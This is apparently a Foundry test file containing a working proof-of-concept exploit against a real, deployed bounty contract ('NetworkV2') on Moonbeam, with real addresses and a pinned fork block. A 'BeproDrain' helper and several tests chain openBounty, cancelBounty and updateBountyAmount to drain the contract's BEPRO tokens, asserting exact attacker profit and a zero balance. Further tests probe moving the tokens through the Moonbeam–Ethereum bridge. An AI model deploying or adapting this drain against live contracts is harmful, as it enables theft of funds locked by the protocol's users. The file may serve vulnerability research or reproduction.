// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface Vm {
    function createSelectFork(string calldata urlOrAlias, uint256 blockNumber) external returns (uint256);
    function createSelectFork(string calldata urlOrAlias) external returns (uint256);
    function store(address target, bytes32 slot, bytes32 value) external;
    function startPrank(address msgSender) external;
    function stopPrank() external;
    function prank(address msgSender) external;
    function deal(address who, uint256 newBalance) external;
    function envOr(string calldata name, string calldata defaultValue) external returns (string memory);
    function label(address addr, string calldata name) external;
}
interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function approve(address,uint256) external returns (bool);
    function allowance(address,address) external view returns (uint256);
    function transfer(address,uint256) external returns (bool);
    function transferFrom(address,address,uint256) external returns (bool);
}
interface INetworkV2 {
    function draftTime() external view returns (uint256);
    function totalNetworkToken() external view returns (uint256);
    function oraclesDistributed() external view returns (uint256);
    function bountiesIndex() external view returns (uint256);
    function closedBounties() external view returns (uint256);
    function canceledBounties() external view returns (uint256);
    function _governor() external view returns (address);
    function getBounty(uint256) external view returns (bytes memory);
    function openBounty(uint256,address,address,uint256,uint256,string calldata,string calldata,string calldata,string calldata,string calldata) external;
    function cancelBounty(uint256) external;
    function updateBountyAmount(uint256,uint256) external;
}
interface IRegistry {
    function totalLockedAmount() external view returns (uint256);
    function cancelFeePercentage() external view returns (uint256);
    function closeFeePercentage() external view returns (uint256);
    function treasury() external view returns (address);
    function isAllowedToken(address,bool) external view returns (bool);
}
interface IBridge {
    function _domainID() external view returns (uint8);
    function _fee() external view returns (uint256);
    function _relayerThreshold() external view returns (uint256);
    function getFee(uint8) external view returns (uint256);
    function _depositCounts(uint8) external view returns (uint64);
    function paused() external view returns (bool);
    function deposit(uint8 destinationDomainID, bytes32 resourceID, bytes calldata depositData, bytes calldata feeData) external payable;
}
contract BeproDrain {
    address constant BEPRO = 0x4EdF8E0778967012D46968ceadb75436d0426f88;
    address constant NET = 0xa9938c8712552Fe0b5312547fA96Ad9f14d58d3C;
    function drain(uint256 n) external {
        IERC20(BEPRO).transferFrom(msg.sender, address(this), n);
        IERC20(BEPRO).approve(NET, type(uint256).max);
        uint256 id = INetworkV2(NET).bountiesIndex() + 1;
        INetworkV2(NET).openBounty(n, BEPRO, address(0), 0, 0, "ex385-cid", "ex385", "repo", "main", "attacker");
        INetworkV2(NET).cancelBounty(id);
        INetworkV2(NET).updateBountyAmount(id, 1);
        IERC20(BEPRO).transfer(msg.sender, IERC20(BEPRO).balanceOf(address(this)));
    }
}
contract Ex385Test {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    uint256 constant MB_BLOCK = 16_796_699;
    address constant NETWORK = 0xa9938c8712552Fe0b5312547fA96Ad9f14d58d3C;
    address constant REGISTRY = 0x34DD5F63437FdC20557a8C6dDAeA056d3661c5e0;
    address constant BEPRO = 0x4EdF8E0778967012D46968ceadb75436d0426f88;
    address constant MB_BRIDGE = 0xc9796B65555B18Fe06a071B9F1ff26b76A4823eC;
    address constant MB_HANDLER = 0x766E33b910Cd6329a0cBD5F72e48Ec162E38A25D;
    bytes32 constant RID = 0x0000000000000000000000cf3c8be2e2c42331da80ef210e9b1b307c03d36a01;
    address constant ETH_BRIDGE = 0xa7E2cE557980618253D9dafdEDb27ecCe2F82167;
    address constant ETH_HANDLER = 0xEa31ca828F53A41bA2864FA194bb8A2d3f11C0C0;
    address constant ETH_BEPRO = 0xCF3C8Be2e2C42331Da80EF210e9B1b307C03d36A;
    address constant ATTACKER = address(0xBEEF54);

    event log_named_uint(string key, uint256 val);
    event log_named_address(string key, address val);
    event log_named_bool(string key, bool val);

    function _forkMoonbeam() internal {
        vm.createSelectFork(vm.envOr("MOONBEAM_RPC", string("https://moonbeam.api.onfinality.io/public")), MB_BLOCK);
    }
    function _giveBepro(uint256 amount) internal {
        vm.store(BEPRO, keccak256(abi.encode(ATTACKER, uint256(2))), bytes32(amount));
    }
    function test_moonbeam_state_fresh() public {
        _forkMoonbeam();
        uint256 b0 = IERC20(BEPRO).balanceOf(NETWORK);
        emit log_named_uint("b0", b0);
        emit log_named_uint("totalNetworkToken", INetworkV2(NETWORK).totalNetworkToken());
        emit log_named_uint("bountiesIndex", INetworkV2(NETWORK).bountiesIndex());
        emit log_named_uint("draftTime", INetworkV2(NETWORK).draftTime());
        emit log_named_bool("isAllowedToken", IRegistry(REGISTRY).isAllowedToken(BEPRO, true));
        require(b0 == 2_382_591_733_174_064_684_127_764, "b0 changed");
    }
    function test_moonbeam_exploit_fresh_pin() public {
        _forkMoonbeam();
        uint256 b0 = IERC20(BEPRO).balanceOf(NETWORK);
        uint256 n = b0 + 1;
        _giveBepro(n);
        vm.startPrank(ATTACKER);
        IERC20(BEPRO).approve(NETWORK, type(uint256).max);
        uint256 id = INetworkV2(NETWORK).bountiesIndex() + 1;
        INetworkV2(NETWORK).openBounty(n, BEPRO, address(0), 0, 0, "ex385-cid", "ex385", "repo", "main", "attacker");
        INetworkV2(NETWORK).cancelBounty(id);
        IERC20(BEPRO).approve(MB_HANDLER, type(uint256).max);
        INetworkV2(NETWORK).updateBountyAmount(id, 1);
        vm.stopPrank();
        uint256 finalBal = IERC20(BEPRO).balanceOf(ATTACKER);
        uint256 fee = n / 100;
        emit log_named_uint("finalBal", finalBal);
        emit log_named_uint("profit", finalBal - n);
        emit log_named_uint("fee", fee);
        emit log_named_uint("contractAfter", IERC20(BEPRO).balanceOf(NETWORK));
        require(finalBal == 4_741_357_549_016_388_721_414_252, "final mismatch");
        require(finalBal - n == 2_358_765_815_842_324_037_286_487, "profit mismatch");
        require(IERC20(BEPRO).balanceOf(NETWORK) == 0, "not drained");
    }
    function test_moonbeam_drain_helper_atomic() public {
        _forkMoonbeam();
        uint256 b0 = IERC20(BEPRO).balanceOf(NETWORK);
        uint256 n = b0 + 1;
        _giveBepro(n);
        BeproDrain helper = new BeproDrain();
        vm.startPrank(ATTACKER);
        IERC20(BEPRO).approve(address(helper), n);
        helper.drain(n);
        vm.stopPrank();
        emit log_named_uint("helperFinalProfit", IERC20(BEPRO).balanceOf(ATTACKER) - n);
        require(IERC20(BEPRO).balanceOf(ATTACKER) == 4_741_357_549_016_388_721_414_252, "helper final");
        require(IERC20(BEPRO).balanceOf(NETWORK) == 0, "helper drain");
    }
    function test_moonbeam_bridge_deposit() public {
        _forkMoonbeam();
        uint256 amount = 1_000_000e18;
        _giveBepro(amount);
        vm.deal(ATTACKER, 100e18);
        uint64 before = IBridge(MB_BRIDGE)._depositCounts(1);
        uint256 tsBefore = IERC20(BEPRO).totalSupply();
        uint256 fee = IBridge(MB_BRIDGE).getFee(1);
        emit log_named_uint("mbFee", fee);
        vm.startPrank(ATTACKER);
        IERC20(BEPRO).approve(MB_HANDLER, amount);
        IBridge(MB_BRIDGE).deposit{value: fee}(1, RID, abi.encode(amount), "");
        vm.stopPrank();
        emit log_named_uint("mbDepositCountBefore", before);
        emit log_named_uint("mbDepositCountAfter", IBridge(MB_BRIDGE)._depositCounts(1));
        emit log_named_uint("mbTotalSupplyBefore", tsBefore);
        emit log_named_uint("mbTotalSupplyAfter", IERC20(BEPRO).totalSupply());
        require(IBridge(MB_BRIDGE)._depositCounts(1) == before + 1, "deposit count");
        require(IERC20(BEPRO).totalSupply() == tsBefore - amount, "burn mismatch");
    }
    function test_eth_bridge_deposit() public {
        vm.createSelectFork(vm.envOr("ETH_RPC", string("https://ethereum-rpc.publicnode.com")));
        uint256 amount = 2_382_591_733_174_064_684_127_765;
        uint64 before = IBridge(ETH_BRIDGE)._depositCounts(9);
        uint256 hBefore = IERC20(ETH_BEPRO).balanceOf(ETH_HANDLER);
        uint256 tsBefore = IERC20(ETH_BEPRO).totalSupply();
        uint256 fee = IBridge(ETH_BRIDGE).getFee(9);
        emit log_named_uint("ethFee", fee);
        // fund attacker from the handler's existing locked BEPRO via prank transfer
        vm.prank(ETH_HANDLER);
        IERC20(ETH_BEPRO).transfer(ATTACKER, amount);
        vm.deal(ATTACKER, 1 ether);
        vm.startPrank(ATTACKER);
        IERC20(ETH_BEPRO).approve(ETH_HANDLER, amount);
        IBridge(ETH_BRIDGE).deposit{value: fee}(9, RID, abi.encode(amount), "");
        vm.stopPrank();
        emit log_named_uint("ethDepositCountBefore", before);
        emit log_named_uint("ethDepositCountAfter", IBridge(ETH_BRIDGE)._depositCounts(9));
        emit log_named_uint("ethHandlerBefore", hBefore);
        emit log_named_uint("ethHandlerAfter", IERC20(ETH_BEPRO).balanceOf(ETH_HANDLER));
        require(IBridge(ETH_BRIDGE)._depositCounts(9) == before + 1, "eth deposit count");
        require(IERC20(ETH_BEPRO).balanceOf(ETH_HANDLER) == hBefore, "eth lock restore mismatch");
        require(IERC20(ETH_BEPRO).totalSupply() == tsBefore, "eth supply changed");
    }
}
